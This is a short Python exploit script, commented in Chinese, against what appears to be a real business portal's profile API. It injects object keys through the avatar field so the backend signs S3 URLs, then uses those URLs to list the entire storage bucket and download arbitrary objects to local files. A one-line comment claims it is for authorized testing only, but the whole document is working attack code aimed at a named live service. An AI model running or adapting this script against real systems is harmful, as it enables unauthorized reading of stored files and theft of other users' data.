#!/usr/bin/env python3
# 用法: python3 s3_key_inject.py <gateway_base> <access_token> [object_key]
# 说明: 仅用于授权测试。第 1 步注入 "/" 列桶；第 2 步用任意键换可下载 URL。
import sys, json, re, time, requests, urllib.parse

GW = sys.argv[1].rstrip('/')
TOK = sys.argv[2]
KEY = sys.argv[3] if len(sys.argv) > 3 else '/'
H = {'Cookie': 'access_token=' + TOK, 'Content-Type': 'application/json',
     'Origin': 'https://business.infini.money',
     'User-Agent': 'Mozilla/5.0 Chrome/124 Safari/537.36'}
S = requests.Session()

def set_key(k):
    r = S.post(GW + '/portal/organization/update-user-profile', json={'avatar': k}, headers=H, timeout=30)
    print('set avatar=%r ->' % k, r.status_code, r.text[:120])
    time.sleep(1)
    d = S.get(GW + '/organization/user/profile', headers={'Cookie': H['Cookie']}, timeout=30).json()
    return (d.get('data') or {}).get('avatar', '')

def main():
    # 1) 列桶
    root = set_key('/')
    print('signed root URL:', root.split('?')[0])
    if root.startswith('http'):
        rr = requests.get(root, timeout=60)
        print('LIST:', rr.status_code, len(rr.content), 'keys=', len(re.findall(rb'<Key>', rr.content)))
        open('s3_root_listing.xml', 'wb').write(rr.content)
        keys = [k.decode() for k in re.findall(rb'<Key>([^<]+)</Key>', rr.content)]
        print('sample keys:', keys[:5])
    # 2) 任意对象读取
    if KEY != '/':
        u = set_key(KEY)
        print('signed obj URL:', u.split('?')[0])
        ro = requests.get(u, timeout=60)
        print('GET:', ro.status_code, len(ro.content), ro.headers.get('content-type'))
        open('s3_object.bin', 'wb').write(ro.content)

if __name__ == '__main__':
    main()
